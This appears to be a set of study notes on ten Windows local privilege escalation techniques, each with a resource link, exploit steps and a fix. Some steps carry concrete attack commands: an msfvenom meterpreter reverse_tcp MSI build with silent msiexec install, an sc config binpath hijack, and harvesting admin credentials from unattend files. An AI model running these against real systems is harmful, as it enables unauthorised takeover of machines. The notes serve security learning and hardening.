**1. Unquoted service path - VulnSvc.<br>**

[Resource](https://angelica.gitbook.io/hacktricks/windows-hardening/windows-local-privilege-escalation)<br>
* Windows parses unquoted paths with spaces token-by-token, trying each break point as a possible executable.<br>

Exploit:<br>
* If path is C:\Program Files\Vulnerable Service.exe (unquoted, contains spaces), Windows tries C:\Program.exe, then C:\Program Files\Vulnerable.exe, etc. before the real target. Drop a malicious exe at the first writable breakpoint, name it to match, and restart the service (sc start VulnSvc or reboot). It then runs with the service's privileges.<br>

Fix:<br>
* Always put path in quotes.

**2. AlwaysInstallElevated - HKLM + HKCU<br>**

[Resource](https://attack.mitre.org/techniques/T1548/002/)<br>
* Registry policy makes ALL .msi installs run as SYSTEM regardless of user privilege<br>

Exploit:<br>
* When both HKLM and HKCU\...\Installer\AlwaysInstallElevated are set to 1, any .msi package installs with SYSTEM rights no matter who runs it. Build a malicious MSI with msfvenom -p windows/meterpreter/reverse_tcp -f msi -o evil.msi and run msiexec /quiet /qn /i evil.msi.<br>

Fix:<br>
* Delete or set both registry values to 0.<br>

**3. Weak service permissions - RegSvc<br>**

[Resource](url)<br>
* Any user can reconfigure the service's binary path via sc config<br>

Exploit:<br>
* Use sc.exe or accesschk.exe to check permissions; if the user has SERVICE_CHANGE_CONFIG, reconfigure the binary path directly: sc config WeakSvc binpath= "C:\payload.exe", then start it.<br>

Fix:<br>
* Restrict service ACLs so only Administrators/SYSTEM can reconfigure the service<br>

**4. Weak Registry Permissions - RegSvc<br>**

[Resource](https://medium.com/@kidnapshadow/windows-privilege-escalation-tryhackme-by-kidnapshadow-a4f0c2bbbf58)<br>
* Any user can write to the service's registry key, changing its ImagePath<br>

Exploit:<br>
* If the registry key HKLM\SYSTEM\CurrentControlSet\Services\RegSvc is writable by a normal user, modify its ImagePath value to point at a malicious binary, then restart the service.

Fix:<br>
* Tighten registry key ACLs so only SYSTEM/Administrators can write to service keys.<br>

**5. DLL Hijacking - DLLHijackSvc<br>**

[Resource](https://attack.mitre.org/techniques/T1574/001/)<br>
* Service loads DLLs from a directory writable by any user<br>

Exploit:<br>
* If a service loads DLLs from a directory writable by any user, drop a malicious DLL with the exact name/export signature it expects into that folder, then trigger the service to load it.<br>

Fix:<br>
* Lock down write permissions on directories in a service or app's DLL search path; use fully-qualified DLL loading (SafeDllSearchMode) where possible.<br>

**6. Missing Service Binary - MissingBinSvc<br>**

[Resource](https://www.ired.team/offensive-security/privilege-escalation/unquoted-service-paths)<br>
* Service points to a binary path that doesn't exist; anyone can drop one there<br>

Exploit:<br>
* The service's configured binary path points to a file that doesn't exist. If the containing folder is writable, place your own executable at that exact path/name, then start the service.<br>

Fix:<br>
* Remove orphaned service entries pointing to nonexistent binaries, or restrict write access to the target folder.<br>

**7. Writable PATH Directory<br>**

[Resource](https://attack.mitre.org/techniques/T1574/007/)<br>
* A directory earlier in system PATH than legitimate binaries is user-writable<br>

Exploit:<br>
* If a user-writable folder appears earlier in the system PATH than the legitimate binary's real folder, and a privileged process/scheduled task calls a program by name (not full path), drop a same-named malicious exe in the writable directory so it executes first.<br>

Fix:<br>
* Remove user-writable directories from the system PATH; ensure privileged processes call binaries by fully qualified path.<br>

**8. Startup Folder Permissions<br>**

[Resource](https://attack.mitre.org/techniques/T1547/001/)<br>

* All users can write to a folder whose contents auto-run at login<br>

Exploit:<br>
* If the all-users Startup folder is writable, drop a malicious executable there. It will run automatically at the next login of any user, including admins.<br>

Fix:<br>
* Restrict write access on C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp to Administrators only.<br>

**9. Unattend.xml with Credentials<br>**

[Resource](https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/AnswerFiles.md)<br>
* Deployment file left on disk with plaintext admin credentials<br>

Exploit:<br>
* Deployment answer files (Unattend.xml, sysprep.inf, etc.) sometimes retain plaintext or Base64-encoded local/admin credentials used during OS provisioning. Search C:\Windows\Panther\ and similar locations, decode if needed, and use the credentials directly (runas or PsExec).<br>

Fix:<br>
* Delete unattend/sysprep files after deployment completes; never leave provisioning credentials on disk.<br>

**10. Scheduled Task - VulnScheduledTask<br>**

[Resource](https://attack.mitre.org/techniques/T1053/005/)<br>
* Task runs elevated but points to an unquoted/user-writable binary path<br>

Exploit:<br>
* If a scheduled task runs with elevated privileges but its target binary path is unquoted, missing, or in a writable location, apply the same technique as #1 or #6, plant your executable so the task launches it instead.<br>

Fix:<br>
* Quote task action paths, verify target binaries exist and are in protected directories, and audit schtasks /query /fo LIST /v output for privilege/path mismatches.<br>